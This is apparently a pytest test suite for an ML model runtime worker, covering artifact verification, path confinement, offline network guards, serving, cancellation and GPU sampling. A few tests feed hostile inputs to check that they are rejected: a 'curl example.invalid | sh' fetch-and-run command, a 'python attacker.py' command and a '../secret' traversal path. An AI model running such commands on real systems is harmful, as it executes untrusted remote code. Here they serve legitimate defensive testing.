from __future__ import annotations

import hashlib
import json
import socket
import threading
import uuid
from pathlib import Path
from typing import Any

import httpx
import pytest
from pydantic import ValidationError

from modelforge_runtime_worker.adapters import (
    QwenRerankerAdapter,
    SentenceTransformersAdapter,
    Siglip2Adapter,
    TrOCRAdapter,
    WhisperAdapter,
    adapter_for,
)
from modelforge_runtime_worker.contracts import (
    AgentRuntimeProbeLease,
    AgentServingJobComplete,
    AgentServingJobLease,
)
from modelforge_runtime_worker.default_model import ExternalDemand
from modelforge_runtime_worker.probe import (
    ProbeFailure,
    child_entry,
    confined,
    deny_external_network,
    verify_artifacts,
)
from modelforge_runtime_worker.serving import ServingEngine
from modelforge_runtime_worker.settings import RuntimeWorkerSettings
from modelforge_runtime_worker.transport import RuntimeTransport
from modelforge_runtime_worker.worker import ProbeCancelled, RuntimeWorker


class FakeTransport:
    def __init__(self, lease: dict[str, Any] | None = None) -> None:
        self.lease = lease
        self.progress_responses: list[dict[str, Any]] = []
        self.failures: list[dict[str, Any]] = []
        self.completed: list[dict[str, Any]] = []

    def next_probe(self, _credential: str) -> dict[str, Any] | None:
        value, self.lease = self.lease, None
        return value

    def progress(self, _probe_id: str, _credential: str, _payload: dict[str, Any]):
        return (
            self.progress_responses.pop(0)
            if self.progress_responses
            else {"cancel_requested": False}
        )

    def complete(self, _probe_id: str, _credential: str, payload: dict[str, Any]):
        self.completed.append(payload)
        return {}

    def fail(self, _probe_id: str, _credential: str, payload: dict[str, Any]):
        self.failures.append(payload)
        return {}

    def close(self) -> None:
        pass


class FakeLabCancellationTransport(FakeTransport):
    def __init__(self, lease: dict[str, Any]) -> None:
        super().__init__()
        self.serving_lease = lease
        self.cancel_polled = threading.Event()
        self.cancellation_acks: list[dict[str, Any]] = []
        self.serving_completions: list[dict[str, Any]] = []
        self.serving_failures: list[dict[str, Any]] = []

    def next_serving_job(self, _credential: str, *, wait_seconds: float = 1.0):
        del wait_seconds
        value, self.serving_lease = self.serving_lease, None
        return value

    def check_serving_job_cancellation(
        self, _job_id: str, _credential: str, _payload: dict[str, Any]
    ) -> dict[str, bool]:
        self.cancel_polled.set()
        return {"cancel_requested": True}

    def acknowledge_serving_job_cancellation(
        self, _job_id: str, _credential: str, payload: dict[str, Any]
    ) -> dict[str, str]:
        self.cancellation_acks.append(payload)
        return {"status": "accepted"}

    def complete_serving_job(self, _job_id: str, _credential: str, payload: dict[str, Any]):
        self.serving_completions.append(payload)
        return {"status": "accepted"}

    def fail_serving_job(self, _job_id: str, _credential: str, payload: dict[str, Any]):
        self.serving_failures.append(payload)
        return {"status": "accepted"}


def lease_payload() -> dict[str, Any]:
    return {
        "probe_id": "00000000-0000-0000-0000-000000000001",
        "lease_token": "x" * 32,
        "lease_expires_at": "2030-01-01T00:00:00Z",
        "artifact_set_id": "00000000-0000-0000-0000-000000000002",
        "revision_sha": "a" * 40,
        "artifact_root": "/models",
        "artifact_relative_path": "repositories/model/" + "a" * 40,
        "expected_manifest": {"files": []},
        "runtime_profile": {
            "id": "00000000-0000-0000-0000-000000000003",
            "adapter": "sentence_transformers",
            "max_sequence_length": 128,
        },
        "runtime_environment": {
            "image_digest": "sha256:" + "b" * 64,
            "fingerprint": "c" * 64,
        },
        "probe_input": "ModelForge runtime compatibility probe",
    }


def serving_lease_payload(operation: str = "load") -> dict[str, Any]:
    return {
        "job_id": "00000000-0000-0000-0000-000000000010",
        "lease_token": "s" * 32,
        "lease_expires_at": "2030-01-01T00:00:00Z",
        "operation": operation,
        "deployment_id": "00000000-0000-0000-0000-000000000011",
        "artifact_set_id": "00000000-0000-0000-0000-000000000002",
        "revision_sha": "a" * 40,
        "artifact_root": "/models",
        "artifact_relative_path": "repositories/model/" + "a" * 40,
        "expected_manifest": {"files": []},
        "runtime_profile": {
            "id": "00000000-0000-0000-0000-000000000003",
            "adapter": "sentence_transformers",
            "max_sequence_length": 128,
            "trust_remote_code": False,
            "network_egress": False,
        },
        "runtime_environment": {
            "image_digest": "sha256:" + "b" * 64,
            "fingerprint": "c" * 64,
        },
        "embedding_space_id": "00000000-0000-0000-0000-000000000012",
        "expected_dimension": 1024,
        "normalize": True,
        "input": ["ModelForge serving"] if operation in {"invoke", "health"} else None,
        "request_id": "00000000-0000-0000-0000-000000000013",
    }


def test_lab_worker_polls_while_inference_runs_and_acks_at_safe_boundary(tmp_path: Path) -> None:
    lease = {
        **serving_lease_payload("invoke"),
        "lab_run_id": "00000000-0000-0000-0000-000000000099",
    }
    transport = FakeLabCancellationTransport(lease)
    worker = RuntimeWorker(make_settings(tmp_path), transport)
    worker.serving.worker_instance_id = "worker-test"

    def slow_safe_inference(_lease: dict[str, Any]) -> AgentServingJobComplete:
        assert transport.cancel_polled.wait(timeout=2)
        return AgentServingJobComplete(
            lease_token=lease["lease_token"],
            worker_instance_id="worker-test",
            state="warm",
            result={"vectors": [[0.0] * 1024], "count": 1},
            metrics={},
            health={},
            runtime_facts={},
        )

    worker.serving.execute = slow_safe_inference  # type: ignore[method-assign]
    assert worker.run_once()

    assert len(transport.cancellation_acks) == 1
    assert transport.cancellation_acks[0]["lease_token"] == lease["lease_token"]
    assert transport.cancellation_acks[0]["state"] == "warm"
    assert transport.serving_completions == []
    assert transport.serving_failures == []


def make_settings(tmp_path: Path) -> RuntimeWorkerSettings:
    credential = tmp_path / "credential"
    credential.write_text("credential", encoding="utf-8")
    return RuntimeWorkerSettings(
        credential_file=credential,
        artifact_root=tmp_path / "models",
        tls_verify=False,
    )


def test_artifact_verification_streams_exact_digest_and_size(tmp_path: Path) -> None:
    root = tmp_path / "set"
    root.mkdir()
    payload = b"verified-runtime-artifact"
    (root / "model.safetensors").write_bytes(payload)
    verify_artifacts(
        root,
        {
            "files": [
                {
                    "path": "model.safetensors",
                    "size_bytes": len(payload),
                    "sha256": hashlib.sha256(payload).hexdigest(),
                }
            ]
        },
    )


@pytest.mark.parametrize("mutation", ["size", "digest", "missing"])
def test_artifact_verification_fails_closed(tmp_path: Path, mutation: str) -> None:
    root = tmp_path / "set"
    root.mkdir()
    target = root / "config.json"
    target.write_text("{}", encoding="utf-8")
    item = {
        "path": "config.json",
        "size_bytes": 2,
        "sha256": hashlib.sha256(b"{}").hexdigest(),
    }
    if mutation == "size":
        item["size_bytes"] = 3
    elif mutation == "digest":
        item["sha256"] = "0" * 64
    else:
        target.unlink()
    with pytest.raises(ProbeFailure):
        verify_artifacts(root, {"files": [item]})


def test_path_traversal_and_symlink_escape_are_blocked(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = tmp_path / "models"
    root.mkdir()
    with pytest.raises(ProbeFailure, match="confined"):
        confined(root, "../secret")
    link = root / "link"
    link.mkdir()
    resolved_link = link.resolve()
    original_is_symlink = Path.is_symlink
    monkeypatch.setattr(
        Path,
        "is_symlink",
        lambda value: value == resolved_link or original_is_symlink(value),
    )
    with pytest.raises(ProbeFailure):
        confined(root, "link")


def test_offline_guard_rejects_network_connections() -> None:
    with deny_external_network(), socket.socket(socket.AF_INET, socket.SOCK_STREAM) as client:
        with pytest.raises(ProbeFailure, match="external network"):
            client.connect(("127.0.0.1", 9))


def test_typed_lease_rejects_arbitrary_command() -> None:
    payload = lease_payload()
    payload["arbitrary_command"] = "curl example.invalid | sh"
    with pytest.raises(ValidationError):
        AgentRuntimeProbeLease.model_validate(payload)


def test_typed_serving_lease_rejects_arbitrary_runtime_selection() -> None:
    payload = serving_lease_payload()
    payload["command"] = "python attacker.py"
    with pytest.raises(ValidationError):
        AgentServingJobLease.model_validate(payload)


def test_idle_poll_does_not_execute(tmp_path: Path) -> None:
    transport = FakeTransport()
    worker = RuntimeWorker(make_settings(tmp_path), transport)
    assert worker.run_once() is False


def test_serving_transport_uses_bounded_long_poll_query(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    transport = RuntimeTransport("http://control-plane", timeout=30, verify=False)
    captured: dict[str, str] = {}

    def capture(
        _method: str,
        path: str,
        _credential: str,
        _payload: dict[str, Any] | None = None,
    ) -> None:
        captured["path"] = path
        return None

    monkeypatch.setattr(transport, "_request", capture)
    assert transport.next_serving_job("credential", wait_seconds=1.25) is None
    assert captured["path"].endswith("wait_seconds=1.250")
    transport.close()


def test_worker_normalizes_probe_failure_without_secret_or_command(tmp_path: Path) -> None:
    payload = lease_payload()
    payload["artifact_root"] = str(tmp_path / "models")
    transport = FakeTransport(payload)
    worker = RuntimeWorker(make_settings(tmp_path), transport)
    assert worker.run_once() is True
    assert transport.failures[0]["failure_code"] == "ARTIFACT_INCOMPLETE"
    serialized = json.dumps(transport.failures)
    assert "credential" not in serialized
    assert "command" not in serialized


def test_cancellation_is_acknowledged_at_progress_boundary(tmp_path: Path) -> None:
    payload = lease_payload()
    transport = FakeTransport()
    transport.progress_responses.append({"cancel_requested": True})
    worker = RuntimeWorker(make_settings(tmp_path), transport)
    with pytest.raises(ProbeCancelled):
        worker._progress(AgentRuntimeProbeLease.model_validate(payload), "loading")


class CaptureQueue:
    def __init__(self) -> None:
        self.messages: list[dict[str, Any]] = []

    def put(self, message: dict[str, Any]) -> None:
        self.messages.append(message)


def test_adapter_registry_is_typed_and_rejects_unimplemented_runtime() -> None:
    assert isinstance(adapter_for("sentence_transformers"), SentenceTransformersAdapter)
    assert isinstance(adapter_for("qwen3_reranker"), QwenRerankerAdapter)
    assert isinstance(adapter_for("transformers_trocr"), TrOCRAdapter)
    assert isinstance(adapter_for("transformers_siglip2"), Siglip2Adapter)
    assert isinstance(adapter_for("transformers_whisper"), WhisperAdapter)
    with pytest.raises(ProbeFailure, match="not executable"):
        adapter_for("vllm")


def test_siglip_text_item_is_not_misclassified_when_optional_image_is_null() -> None:
    assert (
        Siglip2Adapter.item_modality(
            {"image_base64": None, "media_type": None, "text": "a blue circle"}
        )
        == "text"
    )
    assert (
        Siglip2Adapter.item_modality(
            {"image_base64": "cG5n", "media_type": "image/png", "text": None}
        )
        == "image"
    )
    with pytest.raises(ProbeFailure, match="no supported content"):
        Siglip2Adapter.item_modality({"image_base64": None, "media_type": None, "text": " "})


def test_child_normalizes_gpu_oom_without_exception_details(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    queue = CaptureQueue()

    def oom(_path: Path, _lease: dict[str, Any]) -> dict[str, Any]:
        raise RuntimeError("CUDA out of memory: sensitive allocator details")

    monkeypatch.setattr("modelforge_runtime_worker.probe.run_sentence_transformers_probe", oom)
    child_entry(lease_payload(), "/models/exact", queue)
    assert queue.messages[-1] == {
        "type": "failure",
        "code": "GPU_OOM",
        "message": "RuntimeError",
    }


def test_child_normalizes_unexpected_worker_crash(monkeypatch: pytest.MonkeyPatch) -> None:
    queue = CaptureQueue()

    def crash(_path: Path, _lease: dict[str, Any]) -> dict[str, Any]:
        raise ValueError("secret should not cross process boundary")

    monkeypatch.setattr("modelforge_runtime_worker.probe.run_sentence_transformers_probe", crash)
    child_entry(lease_payload(), "/models/exact", queue)
    assert queue.messages[-1]["code"] == "RUNTIME_CRASH"
    assert queue.messages[-1]["message"] == "ValueError"


def test_unload_reclamation_failure_is_detected_without_claiming_success(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    worker = RuntimeWorker(make_settings(tmp_path), FakeTransport())
    samples = iter(
        [
            {"used_vram_bytes": 500 * 1024**2},
            {"used_vram_bytes": 500 * 1024**2},
        ]
    )
    times = iter([0.0, 11.0])
    monkeypatch.setattr("modelforge_runtime_worker.worker.gpu_sample", lambda: next(samples))
    monkeypatch.setattr("modelforge_runtime_worker.worker.time.monotonic", lambda: next(times))
    after, reclaimed = worker._after_unload({"used_vram_bytes": 0})
    assert after["used_vram_bytes"] == 500 * 1024**2
    assert reclaimed is False


class FakeServingAdapter(SentenceTransformersAdapter):
    def inspect_support(self, lease: dict[str, Any]) -> None:
        assert lease["runtime_profile"]["trust_remote_code"] is False

    def prepare(self) -> None:
        pass

    def start(self, _model_path: Path, _profile: dict[str, Any]) -> None:
        self.before = {
            "used_vram_bytes": 100,
            "process_used_vram_bytes": 10,
            "gpu_uuid": "GPU-test",
        }
        self.loaded = {
            "used_vram_bytes": 300,
            "process_used_vram_bytes": 210,
            "gpu_uuid": "GPU-test",
        }
        self.during = self.loaded
        self.load_time_ms = 200.0
        self.model = object()

    def invoke(self, inputs: list[str], *, input_type: str = "raw") -> dict[str, Any]:
        assert input_type in {"raw", "query", "document"}
        self.during = {
            "used_vram_bytes": 320,
            "process_used_vram_bytes": 220,
            "free_vram_bytes": 280,
            "gpu_utilization_percent": 42,
            "temperature_c": 50,
            "power_draw_w": 40.0,
            "gpu_uuid": "GPU-test",
        }
        self.inference = {"finite": True, "dimension": 1024, "normalized": True}
        return {
            "vectors": [[1.0] + [0.0] * 1023 for _ in inputs],
            "count": len(inputs),
            "shape": [len(inputs), 1024],
            "dimension": 1024,
            "finite": True,
            "normalized": True,
            "prompt_tokens": len(inputs) * 4,
            "inference_time_ms": 25.0,
        }

    def collect_runtime_facts(self, _lease: dict[str, Any]) -> dict[str, Any]:
        return {
            "offline_local_only": True,
            "trust_remote_code": False,
            "network_attempts": 0,
        }

    def stop(self) -> None:
        self.model = None

    def unload(self) -> None:
        self.model = None


class FakeRerankerAdapter(QwenRerankerAdapter):
    def inspect_support(self, lease: dict[str, Any]) -> None:
        assert lease["runtime_profile"]["trust_remote_code"] is False
        assert lease["runtime_profile"]["network_egress"] is False

    def prepare(self) -> None:
        pass

    def start(self, _model_path: Path, _profile: dict[str, Any]) -> None:
        self.before = {
            "used_vram_bytes": 100,
            "process_used_vram_bytes": 10,
            "gpu_uuid": "GPU-test",
        }
        self.loaded = {
            "used_vram_bytes": 300,
            "process_used_vram_bytes": 210,
            "gpu_uuid": "GPU-test",
        }
        self.during = self.loaded
        self.load_time_ms = 200.0
        self.model = object()
        self.tokenizer = object()

    def probe(self, _probe_input: str) -> dict[str, Any]:
        self.inference = {"finite": True, "count": 1}
        return {
            "status": "passed",
            "output_type": "ranked_scores",
            "finite": True,
            "count": 1,
            "latency_ms": 5.0,
        }

    def rerank(self, _query: str, documents: list[dict[str, str]], top_n: int) -> dict[str, Any]:
        self.during = {
            "used_vram_bytes": 320,
            "process_used_vram_bytes": 220,
            "temperature_c": 50,
            "power_draw_w": 40.0,
            "gpu_uuid": "GPU-test",
        }
        ordered = list(reversed(documents))[:top_n]
        return {
            "results": [
                {"id": document["id"], "score": 1.0 - index / 10, "rank": index + 1}
                for index, document in enumerate(ordered)
            ],
            "count": len(documents),
            "top_n": top_n,
            "finite": True,
            "prompt_tokens": 12,
            "inference_time_ms": 20.0,
            "timings": {"worker_total_ms": 22.0},
        }

    def collect_runtime_facts(self, _lease: dict[str, Any]) -> dict[str, Any]:
        return {
            "offline_local_only": True,
            "trust_remote_code": False,
            "network_attempts": 0,
        }

    def unload(self) -> None:
        self.model = None
        self.tokenizer = None


def test_serving_engine_load_invoke_warm_reuse_and_unload(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    model_path = tmp_path / "repositories" / "model" / ("a" * 40)
    model_path.mkdir(parents=True)
    payload = serving_lease_payload("load")
    payload["artifact_root"] = str(tmp_path)
    monkeypatch.setattr(
        "modelforge_runtime_worker.serving.adapter_for", lambda _name: FakeServingAdapter()
    )
    monkeypatch.setattr(
        "modelforge_runtime_worker.serving.gpu_sample",
        lambda: {
            "used_vram_bytes": 500,
            "process_used_vram_bytes": 10,
            "temperature_c": 48,
            "power_draw_w": 10.0,
        },
    )
    engine = ServingEngine(tmp_path, reclaim_tolerance_bytes=0)
    loaded = engine.execute(payload)
    assert loaded.state == "warm" and loaded.metrics["loaded_vram_bytes"] == 300
    assert engine.load_count == 1
    duplicate = engine.execute(payload)
    assert duplicate.result["already_resident"] is True and engine.load_count == 1
    invoke = serving_lease_payload("invoke")
    invoke["artifact_root"] = str(tmp_path)
    result = engine.execute(invoke)
    assert result.result["count"] == 1
    assert len(result.result["vectors"][0]) == 1024
    assert result.metrics == {
        "inference_time_ms": 25.0,
        "preprocess_time_ms": 0.0,
        "serialization_time_ms": 0.0,
        "worker_total_time_ms": 25.0,
        "gpu_uuid": "GPU-test",
        "used_vram_bytes": 320,
        "process_used_vram_bytes": 220,
        "free_vram_bytes": 280,
        "gpu_utilization_percent": 42,
        "temperature_c": 50,
        "power_draw_w": 40.0,
    }
    unload = serving_lease_payload("unload")
    unload["artifact_root"] = str(tmp_path)
    unloaded = engine.execute(unload)
    assert unloaded.result["reclaimed"] is True
    assert unloaded.metrics["after_unload_vram_bytes"] == 500
    assert unloaded.metrics["after_unload_process_vram_bytes"] == 10
    assert engine.state == "cold" and engine.deployment_id is None


def test_serving_engine_requires_residency_before_invoke(tmp_path: Path) -> None:
    engine = ServingEngine(tmp_path, reclaim_tolerance_bytes=0)
    payload = serving_lease_payload("invoke")
    payload["artifact_root"] = str(tmp_path)
    with pytest.raises(ProbeFailure, match="not resident"):
        engine.execute(payload)


def test_serving_engine_keeps_two_exact_deployments_resident(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    model_path = tmp_path / "repositories" / "model" / ("a" * 40)
    model_path.mkdir(parents=True)
    monkeypatch.setattr(
        "modelforge_runtime_worker.serving.adapter_for", lambda _name: FakeServingAdapter()
    )
    monkeypatch.setattr(
        "modelforge_runtime_worker.serving.gpu_sample",
        lambda: {
            "used_vram_bytes": 500,
            "process_used_vram_bytes": 10,
            "temperature_c": 48,
            "power_draw_w": 10.0,
        },
    )
    engine = ServingEngine(tmp_path, reclaim_tolerance_bytes=0)
    first = serving_lease_payload("load")
    first["artifact_root"] = str(tmp_path)
    second = {**first, "deployment_id": str(uuid.uuid4()), "job_id": str(uuid.uuid4())}
    engine.execute(first)
    engine.execute(second)
    assert len(engine.slots) == 2
    assert len(engine.state_report().residencies) == 2
    invoke_first = serving_lease_payload("invoke")
    invoke_first["artifact_root"] = str(tmp_path)
    invoke_second = {
        **invoke_first,
        "deployment_id": second["deployment_id"],
        "job_id": str(uuid.uuid4()),
    }
    assert engine.execute(invoke_first).result["count"] == 1
    assert engine.execute(invoke_second).result["count"] == 1
    unload_first = serving_lease_payload("unload")
    unload_first["artifact_root"] = str(tmp_path)
    engine.execute(unload_first)
    assert len(engine.slots) == 1
    assert engine.state == "warm"


def test_reranking_serving_engine_preserves_ids_and_never_returns_content(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    model_path = tmp_path / "repositories" / "model" / ("a" * 40)
    model_path.mkdir(parents=True)
    monkeypatch.setattr(
        "modelforge_runtime_worker.serving.adapter_for", lambda _name: FakeRerankerAdapter()
    )
    engine = ServingEngine(tmp_path, reclaim_tolerance_bytes=0)
    load = serving_lease_payload("load")
    load.update(
        {
            "artifact_root": str(tmp_path),
            "capability": "rag.reranking",
            "embedding_space_id": None,
            "expected_dimension": None,
            "normalize": None,
            "runtime_profile": {
                **load["runtime_profile"],
                "adapter": "qwen3_reranker",
            },
        }
    )
    loaded = engine.execute(load)
    assert loaded.state == "warm"
    invoke = serving_lease_payload("invoke")
    invoke.update(
        {
            "artifact_root": str(tmp_path),
            "capability": "rag.reranking",
            "embedding_space_id": None,
            "expected_dimension": None,
            "normalize": None,
            "input": None,
            "runtime_profile": load["runtime_profile"],
            "rerank_query": "query content",
            "rerank_documents": [
                {"id": "a", "text": "first secret body"},
                {"id": "b", "text": "second secret body"},
            ],
            "top_n": 2,
        }
    )
    result = engine.execute(invoke)
    assert [item["id"] for item in result.result["results"]] == ["b", "a"]
    serialized = json.dumps(result.model_dump(mode="json"))
    assert "secret body" not in serialized
    assert result.runtime_facts["offline_local_only"] is True


def test_worker_state_report_contains_no_artifact_path_or_request_content(tmp_path: Path) -> None:
    report = (
        ServingEngine(tmp_path, reclaim_tolerance_bytes=0).state_report().model_dump(mode="json")
    )
    serialized = json.dumps(report)
    assert report["state"] == "cold"
    assert "artifact" not in serialized
    assert "ModelForge serving" not in serialized


class DemandTransport(FakeTransport):
    def __init__(self, demand: dict[str, Any] | Exception) -> None:
        super().__init__()
        self.demand = demand

    def external_creative_demand(self, _credential: str) -> dict[str, Any]:
        if isinstance(self.demand, Exception):
            raise self.demand
        return self.demand


def test_worker_reads_the_external_creative_demand_for_the_keeper(tmp_path: Path) -> None:
    worker = RuntimeWorker(make_settings(tmp_path), DemandTransport({"queued": 2, "granted": 1}))
    assert worker._external_demand() == ExternalDemand(queued=2, granted=1)


@pytest.mark.parametrize(
    "failure",
    [
        httpx.HTTPStatusError(
            "route missing on a control plane that is not rolled out yet",
            request=httpx.Request("GET", "https://control-plane/"),
            response=httpx.Response(404),
        ),
        httpx.ConnectError("control plane unavailable"),
        {"queued": "many"},
    ],
)
def test_worker_treats_an_unreadable_demand_as_none(
    tmp_path: Path, failure: dict[str, Any] | Exception
) -> None:
    worker = RuntimeWorker(make_settings(tmp_path), DemandTransport(failure))
    assert worker._external_demand() == ExternalDemand()


def test_worker_without_the_transport_method_has_no_demand(tmp_path: Path) -> None:
    worker = RuntimeWorker(make_settings(tmp_path), FakeTransport())
    assert worker._external_demand() == ExternalDemand()


def test_transport_reads_the_demand_route_with_the_node_credential() -> None:
    seen: list[httpx.Request] = []

    def respond(request: httpx.Request) -> httpx.Response:
        seen.append(request)
        return httpx.Response(200, json={"queued": 1, "granted": 0})

    transport = RuntimeTransport("https://control-plane", 5, True)
    transport.client = httpx.Client(
        base_url="https://control-plane", transport=httpx.MockTransport(respond)
    )
    assert transport.external_creative_demand("node-secret") == {"queued": 1, "granted": 0}
    assert seen[0].url.path == "/api/v1/agent/external-creative/demand"
    assert seen[0].headers["authorization"] == "Bearer node-secret"


class FakeIdleTransport(FakeTransport):
    """A control plane with no serving jobs, recording what the idle worker sends."""

    def __init__(self) -> None:
        super().__init__()
        self.state_reports: list[dict[str, Any]] = []
        self.probe_polls = 0

    def report_serving_state(self, _credential: str, payload: dict[str, Any]) -> dict[str, Any]:
        self.state_reports.append(payload)
        return {"desired_operation": "none"}

    def next_serving_job(self, _credential: str, wait_seconds: float = 0.0) -> None:
        return None

    def next_probe(self, credential: str) -> dict[str, Any] | None:
        self.probe_polls += 1
        return super().next_probe(credential)


def test_idle_worker_sends_unchanged_serving_state_only_as_heartbeat(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import modelforge_runtime_worker.worker as worker_module

    now = [100.0]
    monkeypatch.setattr(worker_module, "_idle_clock", lambda: now[0])
    transport = FakeIdleTransport()
    worker = RuntimeWorker(make_settings(tmp_path), transport)

    for _ in range(5):
        assert worker.run_once() is False
        now[0] += 1
    assert len(transport.state_reports) == 1

    now[0] += worker.settings.serving_state_heartbeat_seconds
    worker.run_once()
    assert len(transport.state_reports) == 2

    worker.serving.generation += 1
    worker.run_once()
    assert len(transport.state_reports) == 3
    assert transport.state_reports[-1]["generation"] == worker.serving.generation


def test_failed_serving_state_report_is_retried_on_the_next_pass(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import modelforge_runtime_worker.worker as worker_module

    monkeypatch.setattr(worker_module, "_idle_clock", lambda: 100.0)
    transport = FakeIdleTransport()
    calls = {"count": 0}
    original = transport.report_serving_state

    def flaky(credential: str, payload: dict[str, Any]) -> dict[str, Any]:
        calls["count"] += 1
        if calls["count"] == 1:
            raise httpx.ConnectError("control plane unavailable")
        return original(credential, payload)

    monkeypatch.setattr(transport, "report_serving_state", flaky)
    worker = RuntimeWorker(make_settings(tmp_path), transport)
    with pytest.raises(httpx.ConnectError):
        worker.run_once()
    worker.run_once()
    assert len(transport.state_reports) == 1


def test_idle_worker_asks_for_runtime_probes_once_per_poll_interval(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import modelforge_runtime_worker.worker as worker_module

    now = [100.0]
    monkeypatch.setattr(worker_module, "_idle_clock", lambda: now[0])
    transport = FakeIdleTransport()
    worker = RuntimeWorker(make_settings(tmp_path), transport)

    worker.run_once()
    now[0] += worker.settings.poll_interval_seconds - 1
    worker.run_once()
    assert transport.probe_polls == 1
    now[0] += 1
    worker.run_once()
    assert transport.probe_polls == 2


def test_worker_defaults_keep_idle_round_trips_low() -> None:
    settings = RuntimeWorkerSettings()
    assert settings.serving_long_poll_seconds == 5.0
    assert settings.poll_interval_seconds >= 10
    assert settings.serving_state_heartbeat_seconds <= 15


def test_gpu_sample_does_not_import_torch(monkeypatch: pytest.MonkeyPatch) -> None:
    import sys
    import types

    from modelforge_runtime_worker.probe import gpu_sample

    class Memory:
        used, free = 1, 2

    class Utilization:
        gpu = 0

    fake = types.SimpleNamespace(
        nvmlInit=lambda: None,
        nvmlShutdown=lambda: None,
        nvmlDeviceGetHandleByIndex=lambda _index: object(),
        nvmlDeviceGetMemoryInfo=lambda _handle: Memory(),
        nvmlDeviceGetUtilizationRates=lambda _handle: Utilization(),
        nvmlDeviceGetComputeRunningProcesses=lambda _handle: [],
        nvmlDeviceGetUUID=lambda _handle: "GPU-0",
        nvmlDeviceGetName=lambda _handle: "test",
        nvmlDeviceGetTemperature=lambda _handle, _sensor: 30,
        nvmlDeviceGetPowerUsage=lambda _handle: 7000,
        NVML_TEMPERATURE_GPU=0,
    )
    monkeypatch.setitem(sys.modules, "pynvml", fake)
    monkeypatch.delitem(sys.modules, "torch", raising=False)

    class NoTorch:
        def find_spec(self, name: str, *_args: Any) -> None:
            if name == "torch":
                raise AssertionError("gpu_sample must not import torch")

    finder = NoTorch()
    sys.meta_path.insert(0, finder)
    try:
        sample = gpu_sample()
    finally:
        sys.meta_path.remove(finder)
    assert sample["process_used_vram_bytes"] == 0
    assert "torch" not in sys.modules
